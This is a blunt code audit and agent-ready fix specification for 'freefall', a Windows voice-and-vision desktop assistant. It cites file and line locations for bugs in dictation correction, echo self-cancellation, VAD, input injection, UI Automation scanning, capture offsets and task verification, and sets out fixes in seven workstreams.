# Freefall Brutal Code Audit, Roast & Agent-Ready Fix Spec

> **Purpose:** This file is both a ruthless engineering audit of the `freefall` repository and a **paste-ready execution spec** for coding agents. Every finding cites exact files, line numbers, root causes, failure modes, and concrete fix specs, grouped into clean, non-overlapping Workstreams (**WS-1** through **WS-7**) so you can hand them straight to agents.

---

## Executive Roast: Why This Repo Is Gaslighting You

Let's be brutally honest. On paper, `IMPLEMENTATION_STATUS.md` reads like a NASA launch report — 2,483 tests passing, 133 Rust tests, green CI badges everywhere, microsecond benchmarks. **And yet in real-world use on Windows, the core promise ("see my screen, understand what I mean even if dictation is wrong, and just do the stuff") is held together with duct tape, hardcoded hacks, and tests that literally assert buggy behavior.**

Here are the greatest hits of self-sabotage sitting in `HEAD` right now:

1. **Your "smart" dictation correction is a hardcoded list of 25 ways to mishear `OBS Studio` and `T3 Code`.**
   - Look at `clients/windows-desktop/src/voice/live.rs:127-183`. Someone actually wrote `"obesis" | "obies" | "obeisis" | "ohbeees" | "ohbees" | "obees" | "obiestudio" | "obesstudio" | "obesisstudio" | "obes"` and `"t3coat" | "tthreecoat" | "teethreecoat" | "tee3coat"` by hand. Say `"open spot a fly"` or `"open vs cold"` or `"open slap"`? `instant.py` intercepts it, fails with `open_not_found`, and **aborts the entire task without ever asking the LLM** (`server/session.py:985-1021`). Meanwhile, `brain/prompt.py:83` explicitly tells the LLM *"text you type follows the task as the user said it"*, forcing it to obey garbled STT literally, and `audio/stt.py` passes **zero** screen/app vocabulary hints to Whisper or Gemini.
2. **Your voice assistant cancels itself by listening to its own voice.**
   - In `clients/windows-desktop/src/voice/live.rs:318-344`, when a confirmation is pending, Windows SAPI speaks `"Review the action in Freefall, or say cancel."` into an open mic with zero Acoustic Echo Cancellation and zero mic gating. The mic hears `"cancel"`. And because `"cancel"` is handled at **line 320** while `output::likely_echo(&text)` isn't checked until **line 337**, Freefall literally hears itself say `"cancel"` and aborts its own task.
3. **Clicking an unfocused window in FullScreen Drive mode is mathematically impossible.**
   - In `clients/windows/src/win/input.rs:369-414`, `WinInput::drive` snapshots `GetForegroundWindow()` before a click (`[MouseMove, MouseDown, MouseUp]`) and checks `owner.valid()` (`GetForegroundWindow() == self.front`) before **every** sub-event. When `MouseDown` clicks an unfocused window, Windows switches focus to that window — so before `MouseUp` fires, `owner.valid()` returns `false` and aborts the click with `off_target_window: foreground or layout changed`.
4. **Your offline task verifier rubber-stamps EVERY `done` because `0.5 < 0.5` is `False`.**
   - `src/freefall/decide/local.py:239` unconditionally returns `probability = 0.5` for `step_done`. `src/freefall/brain/loop.py:85` sets `done_threshold = 0.5` and checks `p < self.cfg.done_threshold` (`loop.py:1604`). `0.5 < 0.5` is `False`. Every hallucinated or failed task passes as "verified done" without looking at the screen.
5. **Your Guide/Overlay engine hard-fails on Chrome, Edge, VS Code, Electron, and Office.**
   - `clients/windows/src/win/overlay/guard.rs:58-64` runs `FindAllBuildCache(TreeScope_Subtree)` on the entire window and **returns an error if `count > 3000`**. Every browser and Electron app has 10,000+ UIA nodes. Not only does it freeze the thread for 5–30 seconds, it unconditionally fails when it finishes.
6. **Typing a two-word search query triggers a safety confirmation popup.**
   - `src/freefall/safety/gate.py:200-205` treats **any `type` command containing a space** as `presses_focus` (as if typing `"weather in Tokyo"` is pressing a focused Submit button!). Because `FOCUS_REPORT_LAG_S = 1.2` blinds focus tracking for 1.2 seconds after every click (`dispatch.py:305, 373`), clicking a search box and typing two words triggers `"the focused element is unknown"` and demands manual confirmation.
7. **Every Private-mode WGC screenshot on Windows is shifted by ~7–8 pixels.**
   - `probe.rs` measures `DWMWA_EXTENDED_FRAME_BOUNDS` (excluding the invisible 7px DWM resize border), while WGC captures `GetWindowRect` (including the border), and `capture.rs` stamps the WGC texture at the extended-bounds origin. Every VLM click and overlay is systematically off by ~7–8px.
8. **Your Drive-mode planner is blind to accessibility AND keyboard focus.**
   - In FullScreen Drive mode, `server/session.py:741` passes `elements=None` (zero UIA, zero OCR, zero Set-of-Marks), and `session.py:778` explicitly strips `ax_focus` from the planner's state hint. The model is guessing pixels on a single downscaled JPEG with a 6-turn budget (`max_turns = 6`), and a single error in Drive mode kills the entire task (`dispatch.py:317` disables recovery hints in Drive mode!).
9. **Your Windows VAD slices normal speech in half after 200 ms, even though your own Python VAD has a comment warning that `<500 ms` slices words.**
   - `clients/windows-desktop/src/voice/live.rs:45` uses `self.quiet < 10` (10 × 20ms = 200ms). `src/freefall/audio/vad.py:11-12` literally documents why `<500ms` breaks speech.
10. **Bonus Roast:** `IMPLEMENTATION_STATUS.md` in the root of this public GitHub repo contains internal T3 Code orchestration thread URIs, scheduled task IDs, and agent quota-exhaustion logs (`IMPLEMENTATION_STATUS.md:8-63`). Clean that out before shipping.

---

## How to Hand This to Your Agents

Each Workstream below is scoped to a clean set of files so you can paste one Workstream per agent (or run them in parallel):

| Workstream | Focus | Primary Files |
|---|---|---|
| **WS-1** | Smart "See the Screen & Do the Stuff" (Vision, Grounding, Verification, Recovery) | `src/freefall/brain/loop.py`, `src/freefall/brain/prompt.py`, `src/freefall/elements.py`, `src/freefall/server/session.py`, `src/freefall/server/dispatch.py`, `src/freefall/app_notes.py` |
| **WS-2** | Smart Dictation-Error Resilience, Voice, STT, VAD & Echo Cancellation | `src/freefall/audio/*`, `src/freefall/instant.py`, `src/freefall/live/*`, `clients/windows-desktop/src/voice.rs`, `clients/windows-desktop/src/voice/live.rs`, `clients/windows-desktop/src/speech.rs`, `clients/windows-desktop/src/bridge.py` |
| **WS-3** | Windows Native Engine & Rust Client Core Bugs | `clients/windows/src/*`, `clients/core/src/*` |
| **WS-4** | Python Brain, Deciders & LLM Provider Bugs | `src/freefall/decide/*`, `src/freefall/providers/*`, `src/freefall/brain/loop.py` |
| **WS-5** | Server Lifecycle, Tauri Desktop App & IPC Stability | `src/freefall/server/*`, `clients/windows-desktop/src/{main,controller,brain,library,credentials}.rs`, `clients/windows-desktop/ui/*` |
| **WS-6** | Safety Gate (Bypasses + False Positives), Privacy, Security & Win32 Input | `src/freefall/safety/*`, `src/freefall/open_links.py`, `src/freefall/redact.py`, `src/freefall/config.py`, `src/freefall/act/{windows,interrupt_win,executor,events}.py`, `src/freefall/_windows_security.py` |
| **WS-7** | Edge-Case Regression Matrix & Test Plan | `tests/`, `clients/windows/tests/`, `clients/windows-desktop/tests/` |

---

## WS-1: Smart "See the Screen & Do the Stuff" (Vision, Grounding, Execution & Recovery)

### Goal
Make Freefall genuinely see what is on the screen (foreground app, UIA controls, focused element, dialogs, scrollable regions, before/after state), ground actions accurately, verify every action actually worked, and recover gracefully instead of dying on the first hiccup.

### Findings & Required Fixes

#### [WS-1.1] CRITICAL — Expose UIA Elements, `ax_focus`, and `dialog` Context to the Planner (Including Drive Mode)
- **Where:** `src/freefall/server/session.py:741, 778`, `src/freefall/elements.py:103-124, 165-166`
- **Problem:**
  1. `session.py:741` passes `elements=self.elements if self.target_app and not self.local else None`. In FullScreen Drive mode, the planner receives **zero** accessibility elements and **zero** OCR — pure pixel guessing on a downscaled JPEG.
  2. `session.py:778` explicitly strips `ax_focus` from `state_hint` sent to the planner (`"for the safety gate only"`). The planner cannot know whether a text box, button, or wrong window currently has keyboard focus before typing.
  3. `elements.py:103-124` (`ElementTable.lines()`) omits `el["dialog"]` even though it parsed it, and `elements.py:165-166` silently drops off-screen elements without telling the model scrollable content exists.
- **Fix Spec:**
  1. In Drive mode, query the active foreground window's UIA tree (bounded, see WS-3.4) and pass it to the planner alongside the full-screen frame (clearly labeled with the active window title/process).
  2. Include a safe summary of `ax_focus` (`role`, `title`/label, `editable: bool`, `secure: bool`, never `value` if secure) in `state_hint` so the planner knows if a text field is already focused.
  3. Include `dialog=true` markers in `ElementTable.lines()` and append a summary count of off-screen elements (`"(+N elements above/below viewport — scroll to reveal)"`).
  4. Optional high-leverage smart upgrade: render lightweight **Set-of-Marks (SoM)** numbered badges on interactive UIA bounding boxes (or send SoM on retry/inspect turns) and add a local OCR fallback (Windows `Windows.Media.Ocr` / WinRT OCR) when UIA returns `< 5` elements (e.g., Electron/canvas/Citrix/remote apps).

#### [WS-1.2] HIGH — Enable Recovery in Drive Mode & Raise Rigid Turn Budget
- **Where:** `src/freefall/server/dispatch.py:317, 447-455`, `src/freefall/brain/loop.py:78`
- **Problem:**
  1. `dispatch.py:317` disables `RECOVERY_HINTS` in `drive` mode — any non-`stale_target` error or single safety denial triggers `killswitch.trigger()` and kills the whole task instead of letting the planner recover (e.g., dismiss a modal, click to focus, or pick an alternative path).
  2. `BrainConfig.max_turns = 6` (`loop.py:78`) is too low for multi-step tasks (especially when `desktop_voice` on Windows limits clicking to 1 per turn).
- **Fix Spec:**
  1. Allow non-fatal errors (focus failure, element not found, popup occlusion, denied optional step) in Drive mode to feed structured recovery hints back to the planner instead of tripping the killswitch; only trip the killswitch on explicit user abort, privacy/guard violation, or repeated unrecoverable errors.
  2. Raise default `max_turns` (e.g., `12`–`15` for multi-step desktop tasks) while keeping loop/repeat detection tight (WS-1.4).

#### [WS-1.3] HIGH — Fix Action Verification & `_settle()` Stability (Stop Acting on Spinners & Blind Failures)
- **Where:** `src/freefall/brain/loop.py:81-82, 1344-1366`
- **Problem:**
  1. `wait_change_after` returns on the **very first** changed frame (e.g., button hover highlight or page-transition start), feeding a half-rendered loading spinner to the next turn.
  2. `app_response_timeout_s = 1.5` is too short for browser/Electron navigation.
  3. `_settle()` only checks `no_change` for `click`, `double`, `el_press`, and `press return`. `type`, `el_type`, `scroll`, `drag`, `open`, and shortcuts (`ctrl+l`, `alt+tab`) have **zero** no-change detection!
  4. `frames_per_turn = 1` gives the model no before/after visual diff.
- **Fix Spec:**
  1. After detecting the first frame change, wait for **visual stability** (e.g., 2 consecutive frames with low diff or a 250–400 ms settle window, capped at ~2.5s) before taking the next turn's screenshot.
  2. Extend `no_change` detection to `type`, `el_type`, `scroll`, `open`, and navigation shortcuts; feed explicit `"Action produced no visible screen change; verify focus/target before retrying"` feedback to the planner.
  3. When a `click` + `type` + `press return` batch is streamed, pause after `click` if focus confirmation (`ax_focus.editable`) is missing or unverified before typing.

#### [WS-1.4] HIGH — Fix Coordinate-Jitter Repeat Detection & Spurious `_replan_watch` / Interrupt Misclassification
- **Where:** `src/freefall/brain/loop.py:1253-1288, 1290-1314, 1505-1514`, `src/freefall/server/dispatch.py:443`
- **Problem:**
  1. `_repeats()` compares exact `cmd.as_written` strings (`click 512 300` vs `click 514 301` never matches), letting stuck models burn all turns clicking a dead button.
  2. `_run()` treats `self.interrupt("needs_replan")` and `self.interrupt("command rejected")` as **user takeovers**, stalling 1.5s for `user_idle` and telling the model `"The user interrupted"`.
  3. `_replan_watch` uses the previous turn's `_last_dispatch_t` and treats slow app reactions (>1.0s) as unexpected changes.
- **Fix Spec:**
  1. Canonicalize actions in `_repeats()` by bucketing coordinates to a 16px grid and normalizing verb/args (`cmd.raw`).
  2. Track `self._interrupt_reason`; only wait for `user_idle` and emit `"The user interrupted"` when `reason == "user input"`.
  3. Reset `_last_dispatch_t` per turn and debounce `_replan_watch` properly.

#### [WS-1.5] MEDIUM — Wire Deictic Grounding (`ground_target`), Fix `app_notes` Fuzzy Match & Platform Units
- **Where:** `src/freefall/brain/loop.py:50, 361, 1049`, `src/freefall/server/session.py:731-765`, `src/freefall/brain/prompt.py:393`, `src/freefall/app_notes.py:77-84`
- **Problem:**
  1. `ground_target()` ("click this/that") is dead code in the server app because `session.py` never passes `ax_chain` or `cursor` to `SessionBrain`.
  2. `app_notes.py:77-84` uses exact string matching (`"Chrome"` never matches `"Google Chrome"`).
  3. `prompt.py:393` uses `local_platform()` (server OS) instead of client `platform` for `px` vs `pt`.
  4. `loop.py:1049` mixes pixel bounds into a `norm1000` model prompt.
- **Fix Spec:**
  1. Pass cursor position (and hovered UIA element if available) from client frame metadata into `SessionBrain` so `"click this"` / `"close that"` works.
  2. Reuse `same_app()` normalization in `app_notes.py`.
  3. Thread client `platform` into `prompt.py:393` and format `inspect` zoom bounds in the same coordinate space (`norm1000` vs `px`) as the model.

---

## WS-2: Smart Dictation-Error Resilience, Voice, STT, VAD & Echo Cancellation

### Goal
Even when dictation is garbled, accented, mumbled, cut off, or phonetically wrong (e.g., `"open spot a fly"`, `"click the safe button"`, `"send to john dough"`, `"um wait no open vs cold"`), Freefall should use **screen context + installed apps + LLM intent inference** to figure out what the user meant and just do it — without ever hearing its own TTS voice or chopping sentences in half.

### Findings & Required Fixes

#### [WS-2.1] CRITICAL — Kill the Hardcoded 2-App Typo Table & Add Real Screen-Context Dictation Repair
- **Where:** `clients/windows-desktop/src/voice/live.rs:101-186`, `src/freefall/audio/stt.py:134-164`, `src/freefall/brain/prompt.py:48-85`, `src/freefall/instant.py:80, 174-202`, `src/freefall/server/session.py:851-854, 985-1021`
- **Problem:**
  1. `voice/live.rs:127-183` hardcodes ~25 typos for only `OBS Studio` and `T3 Code`. Every other app fails.
  2. `audio/stt.py` sends **zero** `prompt`/context hints to OpenAI Whisper, Groq, LocalWhisper, or Gemini STT.
  3. `brain/prompt.py:83` tells the planner *"text you type follows the task as the user said it"*, pushing it to type/obey garbled STT literally instead of repairing it from screen context.
  4. `server/session.py:851-854, 985-1021` runs `instant.match(text)` **before** the LLM and **hard-fails** on `open_not_found` (`open "spot a fly"`) without ever falling back to the planner!
  5. `instant.py:80` matches bare `"back"` (fragmented speech fires `alt+left` immediately) and `instant.py:174-186` turns `"type message"` into literally typing `"message"`.
  6. `voice/live.rs:101-115` strips polite prefixes in a single fixed pass (fails on `"please can you..."`, `"um"`, `"uh"`, `"hey"`, `"okay"`).
- **Fix Spec (The Smart Dictation Pipeline):**
  1. **STT Vocabulary Biasing (`audio/stt.py`, `live/openai.py`, `session.py`):** Build a compact dynamic STT prompt (`<= 200` tokens) from: active app name, window title, top visible UIA button/tab/menu labels, recently used app names, and user custom glossary. Pass it as Whisper's `prompt` field, Gemini's transcription prompt, and OpenAI Realtime's `input_audio_transcription.prompt`.
  2. **Planner-Side Intent & Dictation Repair (`brain/prompt.py`):** Add a dedicated system instruction:
     > *"User commands often come from noisy voice dictation and may contain phonetic mishearings, homophones, split/merged words, dropped articles, filler words, or self-corrections (e.g. 'open spot a fly' -> Spotify, 'click safe' -> Save, 'delete wait no archive' -> Archive). Always cross-reference the screenshot, active window, and visible UI labels to infer the user's true intent and execute it. Fix obvious STT typos in UI targets and app names automatically; only ask with `say` if multiple genuinely different actions are equally plausible or the action is destructive."*
  3. **Fallback-to-Planner on Instant Failure (`server/session.py:run_instant`):** Whenever `run_instant()` fails with a non-mutating error (`open_not_found`, off-frame `click`, unrecognized target), **do not abort** — automatically fall back to the LLM planner with the original utterance + screenshot so the VLM can fuzzy-match the app/icon/action!
  4. **Replace Hardcoded App Typos with Dynamic Fuzzy + Phonetic Matching (`voice/live.rs`, `bridge.py`):** Match `open/launch/start <spoken>` against the live list of installed Start Menu apps + running windows using normalized Levenshtein + phonetic key (Double Metaphone / Soundex). Only auto-launch locally if confidence is high (e.g., score >= 0.85 and unique top match); otherwise pass to the LLM planner.
  5. **Tighten `instant.py` & Filler Stripping:** Loop prefix/filler stripping (`um`, `uh`, `like`, `okay`, `hey`, `please`, `can you`, `could you`) until convergence. Never match bare `"back"` or unquoted single-noun `"type message"` / `"type email"` as instant commands.

#### [WS-2.2] CRITICAL — Fix Echo / Self-Cancellation Feedback Loop
- **Where:** `clients/windows-desktop/src/voice/live.rs:306-345, 520-603`, `clients/windows-desktop/src/speech.rs:101-108, 161-189`, `src/freefall/live/agent.py:294-310, 410-412`
- **Problem:**
  1. `voice/live.rs:318-339` processes `"stop"`, `"cancel"`, `"end session"`, `"mute microphone"`, `"clear drawings"` **before** checking `output::likely_echo(&text)`. SAPI saying `"Review the action in Freefall, or say cancel."` literally cancels the task on itself!
  2. `speech.rs:163-189` uses exact contiguous word-window equality and a 3-second expiry (shorter than CPU STT latency!), so any 1-word STT difference or slow decode dispatches the assistant's own reply as a user command.
  3. Zero AEC or half-duplex mic gating while SAPI or `LiveAgent` (`agent.py:410-412`) plays audio, causing `LiveAgent` to self-interrupt in a stutter loop.
- **Fix Spec:**
  1. Implement **half-duplex mic gating** (mute/discard mic frames while TTS/audio_out is actively playing + 350 ms acoustic tail) OR integrate Windows WASAPI Voice Capture DSP AEC. Allow barge-in via hotkey (Space / `Ctrl+Shift+Space` / Esc).
  2. Move `likely_echo` check **above** control commands (`stop`/`cancel`), timestamp echo windows against **audio capture start/end time** (not decode completion time), store a ring buffer of the last 5 spoken replies, and use fuzzy token Jaccard / normalized edit distance (min >= 2 tokens) instead of exact contiguous window match.

#### [WS-2.3] CRITICAL — Fix Windows Live `Endpoint` VAD (200ms Slicing, Noise-Floor Lockup, Sync Decode Stall)
- **Where:** `clients/windows-desktop/src/voice/live.rs:9-63, 346-355, 540-581`
- **Problem:**
  1. 200 ms hangover (`self.quiet < 10`) chops normal pauses into broken fragments.
  2. `self.floor` never updates while `samples` is non-empty -> rising AC/fan noise locks `Endpoint` in an endless 28-second recording loop.
  3. Hard RMS floor `220.0` rejects quiet mics; `voiced >= 6` (120ms) drops crisp `"stop"`/`"go"`/`"yes"`.
  4. `decode()` (up to 45s) and `dispatch()` (up to 3s sleep) run synchronously on the capture-drain loop while `cpal` keeps buffering audio into `data` — feeding stale/echo audio into `Endpoint` after completion.
- **Fix Spec:**
  1. Raise hangover to `550–650 ms` (28–32 frames at 20ms); add noise-escape floor adaptation (mirroring `src/freefall/audio/vad.py`); lower min voiced frames to `3–4` for short commands.
  2. Decouple capture/endpointing onto its own channel/worker from `decode()`/`dispatch()`, and flush/drop audio captured while half-duplex TTS is playing.
  3. Unify stop-word matching with `utterance.py:58-142` so `"stop it"`, `"never mind"`, `"abort"`, and non-English stops work in Windows Live mode.

#### [WS-2.4] CRITICAL — Fix `windows_worker.py` / `bridge.py` / `voice.rs` Subprocess Crashes, Pipe Desync & Whisper Hallucinations
- **Where:** `src/freefall/audio/windows_worker.py:65-110`, `src/freefall/audio/utterance.py:25-43`, `clients/windows-desktop/src/bridge.py:18-28, 49-56, 401-411`, `clients/windows-desktop/src/voice.rs:107-175, 202-208, 250-289, 548-554, 667-673`
- **Problem:**
  1. `windows_worker.py:92-96`: `preview.result().strip()` has no `try/except` -> any preview error crashes the whole live dictation.
  2. `windows_worker.py:104-105` never calls `clean_transcript()`, and `utterance.py:35-43` doesn't filter Whisper silence hallucinations (`"Thank you."`, `"Thanks for watching."`, `"MBC News"`, `"Subscribe"`, `"Amara.org"`, `"[BLANK_AUDIO]"`). Also `any(abs(sample) > 128)` triggers on a single click sample.
  3. `bridge.py:406-411`: Early error in `_dictate()` leaves raw binary PCM in stdin -> next loop calls `json.loads(raw_pcm)` and kills the worker silently (`stderr=Stdio::null()`). `read_packet()` crashes with `struct.error` on 1–4 byte EOF; `Pipe.write` has no lock.
  4. `voice.rs:205, 549`: Warm `DECODER` binds `pipe.cancelled` to a dummy `Arc::default()`, ignoring `control.cancel`; `save_preferences` leaks the old 700 MB decoder when switching models.
  5. `voice.rs:109-111, 162-168, 257-265, 285-289, 667-673`: Global PTT `Ctrl+Shift+Space` self-cancels on async `set_focus()` race, cuts off if `Ctrl` is released 50ms before `Space`, races on hotkey re-registration, destroys 25s dictations on focus blur, and uses `.lock().unwrap()` on global mutexes.
- **Fix Spec:**
  1. Wrap `preview.result()` in `try/except`; replace `abs(sample) > 128` with windowed RMS + all-zero muted-mic detection; call `clean_transcript()` + Whisper hallucination & `no_speech_prob` / `avg_logprob` filtering (`verbose_json` on cloud STT).
  2. In `bridge.py`, drain stdin until `"finish"` (or exit cleanly) on early `_dictate` error; guard `len(header) != HEADER.size`; add a `threading.Lock` in `Pipe.write`.
  3. Link `control.cancel` properly on warm `DECODER`; evict `DECODER` on model change; join old hotkey thread before re-registering; track `VK_SPACE` alone once PTT starts; add focus grace period; replace `.lock().unwrap()` with poison-safe locking.

#### [WS-2.5] HIGH — Fix `VoicePipeline`, `EnergyVAD` O(N²) Copy, Resampling Aliasing & `local_speech.py` Bugs
- **Where:** `src/freefall/audio/voice.py:112-188`, `src/freefall/audio/vad.py:67-111`, `src/freefall/audio/sources.py:50-102`, `src/freefall/audio/local_speech.py:123-225, 365-416`, `src/freefall/audio/stt.py:134-216`
- **Problem:**
  1. `vad.py:94` copies `bytes(self._buf)` on every 30ms chunk (~213 MB copied per 20s utterance); odd-byte chunks misalign 16-bit PCM into static noise; `_pre[-10:]` is chunk-count based, not ms-based.
  2. `voice.py:134-156`: Early `on_intent` fires at `>=4` words while user is still speaking (breaks mid-sentence self-corrections `"delete... wait no"`) and can race out-of-order with `on_final`.
  3. `sources.py`, `local_speech.py`, `live/base.py`: Linear-interpolation resampling with **no anti-aliasing low-pass filter** (48kHz -> 16kHz folds >8kHz noise into speech); `live/base.py:103-109` runs pure-Python sample loop on the asyncio event loop; `sources.py:87-102` hardcodes 16kHz (fails on 48kHz-only WASAPI mics).
  4. `local_speech.py`: `runtime_available()` ignores `transcribe_cpp`; local Whisper ignores configured `language` hint (`languages=()`).
  5. `stt.py:198`: Gemini STT caps `maxOutputTokens: 256` (truncates dictations >~180 words); cloud STT uploads uncompressed 24kHz WAV without checking 25 MB limit.
- **Fix Spec:**
  1. Copy VAD buffer only when actually scheduling a partial or on `"end"`; add 1-byte odd-chunk carry; size `_pre` by samples.
  2. Restrict early `on_intent` to non-mutating speculative prep (never execute destructive/mutating commands before final) and await `pending` cleanly before `_final`.
  3. Add low-pass filtered polyphase resampling off the event loop; open mics at native rate and resample.
  4. Fix `runtime_available()` for `transcribe_cpp`, pass `language` hint to Whisper, raise Gemini `maxOutputTokens` to `2048`, and downsample cloud uploads to 16kHz.

---

## WS-3: Windows Native Engine & Rust Client Core Bugs

### Findings & Required Fixes

#### [WS-3.1] CRITICAL — `WinInput::drive` Breaks Every Click on an Unfocused Window in FullScreen Drive Mode
- **Where:** `clients/windows/src/win/input.rs:369-381, 412-414`, `clients/windows/src/keys.rs:263-284`
- **Root Cause:** `Click` expands to `[MouseMove, MouseDown, MouseUp]`. `owner.valid()` checks `GetForegroundWindow() == self.front` before each event. `MouseDown` on an unfocused window switches foreground -> `MouseUp` aborts with `off_target_window`.
- **Fix Spec:** Only enforce `GetForegroundWindow() == self.front` when `target.is_some()` (Private mode) or for keyboard/typing events (`KeyDown`/`Unicode`). In FullScreen Drive mode, mouse clicks are expected to change foreground focus.

#### [WS-3.2] CRITICAL — `glide()` & `click_point()` Fail on ±1px `SendInput` Rounding & Multi-Monitor Dead Zones
- **Where:** `clients/windows/src/win/input.rs:315-356, 422-430`, `clients/windows/src/keys.rs:129-135`
- **Root Cause:** Exact `cursor()? != expected` and `cursor()? != end` fail whenever `SendInput`'s `0..65535` virtual-desktop mapping rounds by ±1px or when straight-line interpolation crosses a non-rectangular multi-monitor dead zone. Also `MouseMove` is posted twice.
- **Fix Spec:** Replace exact pixel equality with a `<= 2px` tolerance (or track actual post-`SendInput` cursor and rely on `InputArbiter`'s `WH_MOUSE_LL` `EVENT_TAG` for user-takeover detection), and remove the redundant `MouseMove`.

#### [WS-3.3] CRITICAL — Private-Mode WGC Capture Has a Systematic ~7–8px Coordinate Shift
- **Where:** `clients/windows/src/win/probe.rs:164-173`, `clients/windows/src/win/capture.rs:374-376, 508-516`, `clients/windows/src/frame.rs:82-123`
- **Root Cause:** `DWMWA_EXTENDED_FRAME_BOUNDS` (excludes ~7px invisible DWM border) is used as `Layer::origin`, while `CreateForWindow` captures `GetWindowRect` (includes the border).
- **Fix Spec:** Store both `window_rect` (`GetWindowRect`) and `extended_bounds` (`DWMWA_EXTENDED_FRAME_BOUNDS`) on `RawWindow`. Use `window_rect` top-left as `Layer::origin` and `extended_bounds` intersected with display as `Layer::keep`.

#### [WS-3.4] CRITICAL — UIA Subtree Walk Hangs on Chrome/Electron/Office & `Guard::scan` Hard-Fails at `>3000` Nodes
- **Where:** `clients/windows/src/win/ax.rs:75-81, 118-135, 173-181, 264`, `clients/windows/src/win/overlay/guard.rs:58-64`, `clients/windows/src/uia.rs:83-85`
- **Root Cause:**
  1. `FindAllBuildCache(TreeScope_Subtree)` ignores `StopToken`/deadline and blocks 5–30s on browsers/Electron/Office, then `guard.rs:62` hard-fails if `count > 3000`, breaking ALL overlays.
  2. `WinAx::read` calls `self.verify()` twice per `EDIT`/`COMBO_BOX`, triggering ~2,000 live cross-process COM RPCs + `OpenProcess` calls on deep DOMs.
  3. `uia::readable()` rejects WebView2 child processes (`msedgewebview2.exe`), pruning Outlook/Teams/Office/Tauri subtrees and masking the entire webview as a password field!
- **Fix Spec:**
  1. Replace monolithic `TreeScope_Subtree` calls with bounded iterative BFS/DFS (`IUIAutomationTreeWalker` + `TreeScope_Element`) checking `StopToken`, deadline, and node cap on every step.
  2. In `Guard::scan`, query with `PropertyCondition(UIA_IsPasswordPropertyId, true)` (or bounded iterative walk) instead of `CreateTrueCondition()` + hard fail at 3000.
  3. Memoize verified ancestor handles per `tree()` call in `WinAx::read`.
  4. Allow verified descendant WebView2 child processes (parent PID + creation time >= target start time) when `is_password == Some(false)`.

#### [WS-3.5] CRITICAL — COM Apartment Leak & Tauri Window Self-Capture on First Frame
- **Where:** `clients/windows/src/win/mod.rs:25-44`, `clients/windows-desktop/src/main.rs:230-244`, `clients/windows/src/desktop.rs:475-478`
- **Root Cause:**
  1. `win::init()` calls `CoInitializeEx` without ever calling `CoUninitialize` when session/guide threads exit.
  2. Tauri minimizes its main window asynchronously *after* `host.start()`, so `desktop::run`'s first `capture_once()` photographs Freefall's own UI.
- **Fix Spec:**
  1. Return an RAII `ComGuard` from `win::init()` that calls `CoUninitialize()` on `Drop` after all COM objects drop.
  2. Hide/minimize the Tauri main window *before* `host.start()` (and/or set `WDA_EXCLUDEFROMCAPTURE` on it while sharing).

#### [WS-3.6] HIGH — Overlay Topmost Z-Order Bug, WGC WARP/Stale Frames, Admin Process Blindness & Core Client Bugs
- **Where:** `clients/windows/src/win/overlay/panel.rs:61-85, 187-196`, `clients/windows/src/win/capture.rs:62-94, 239-240, 281-300`, `clients/windows/src/win/probe.rs:39`, `clients/windows/src/win/monitor.rs:106, 182-191`, `clients/core/src/{privacy.rs:229, session.rs:308,774, transport.rs:45-64}`
- **Fixes Required:**
  1. **Topmost Z-order (`panel.rs:68-69`):** When `target_topmost == true && prev.is_none()`, place panel at `HWND_TOPMOST` (not `NoTopmost`, which hides overlays behind always-on-top windows!). Update the buggy unit test at line 373.
  2. **WGC WARP + device-removed + stale frame (`capture.rs`):** Fall back to `D3D_DRIVER_TYPE_WARP` for RDP/VMs; recreate `D3d` on `DXGI_ERROR_DEVICE_REMOVED`; track WGC `SystemRelativeTime` so 85ms post-input capture doesn't stamp a stale `self.last` with `now()`; cache staging texture instead of reallocating every frame; don't wipe all monitors if one `GetDpiForMonitor` fails.
  3. **Win10 1903/1909 `WDA_EXCLUDEFROMCAPTURE` (`panel.rs:187`):** Require Win10 2004 (19041) or degrade gracefully.
  4. **Admin process blindness (`probe.rs:39`):** Remove `PROCESS_SYNCHRONIZE` from `OpenProcess` (use `PROCESS_QUERY_LIMITED_INFORMATION` + `GetExitCodeProcess`), and explicitly detect/report UIPI elevation errors instead of cryptic `"off_target_window"`.
  5. **Hook channel & teardown (`monitor.rs`):** Use bounded channel prioritizing Esc/clicks over 1000Hz `MouseMove`; retry `PostThreadMessageW` on `Drop`.
  6. **Rust Core (`core/src/`):** Filter out `0x0` collapsed UIA elements in `privacy.rs:229`; store `approved_command` in a map by `cmd_id` in `session.rs`; don't let `clear_drawings()?` mask `post_checked` errors; iterate all resolved loopback addresses (`[::1]` + `127.0.0.1`) in `transport.rs:45-64`.

---

## WS-4: Python Brain, Deciders & LLM Provider Bugs

### Findings & Required Fixes

#### [WS-4.1] CRITICAL — `LocalDecider` Rubber-Stamps Every `done` (`0.5 < 0.5 == False`)
- **Where:** `src/freefall/decide/local.py:238-239`, `src/freefall/brain/loop.py:85, 1604`
- **Fix Spec:** Return `probability = None` (unverifiable) for visual predicates (`step_done`, `needs_replan`) in `LocalDecider`, and do not treat `None` as visually verified. Expand `IMPERATIVE` (`local.py:47-51`) to include common natural voice verbs (`zoom`, `undo`, `redo`, `delete`, `save`, `copy`, `paste`, `refresh`, `reload`, `back`, `forward`, `next`, `previous`, `what's`, `show`).

#### [WS-4.2] CRITICAL — `GeminiComputerUseProvider` Denormalizes Against `inspect` Crop, Uses Server OS, Mis-Scales `magnitude_in_pixels` & Breaks `done`
- **Where:** `src/freefall/providers/gemini_computer_use.py:127, 238-247, 262, 459-460, 529-537`
- **Fix Spec:**
  1. Denormalize against the base full-screen frame dimensions (NOT `images[-1]`, which is the zoomed `inspect` crop).
  2. Use client `platform` instead of `sys.platform` for `ctrl+a` vs `cmd+a`.
  3. Do not run `denormalize_magnitude` on `magnitude_in_pixels` (only on normalized `magnitude`).
  4. Emit `done` (not bare `say` which triggers `status="asked"`) when Gemini Computer Use finishes with text and no function calls.

#### [WS-4.3] CRITICAL — `Brain._turn()` Producer/Consumer Race & AX Fallback Dropping `targets`/`held`
- **Where:** `src/freefall/brain/loop.py:532-597, 704-826, 1114-1186`
- **Fix Spec:**
  1. Preserve `plan = self._plan(cmd)` and pass `**plan` into `self.gate.assess(..., allow_fast=False, **plan)` at `loop.py:818` when `AX_FOCUS_FAILED` falls back to clicking/typing.
  2. Re-evaluate/synchronize `_focus`, `_pointer_at`, `_planned_held` when an earlier streamed command fails/is denied before dispatching subsequent queued commands.
  3. Await `replan_task` after `replan_task.cancel()` in `finally:` (`loop.py:1218`) and cap `confirmed`/`transcript`/`timings` growth.

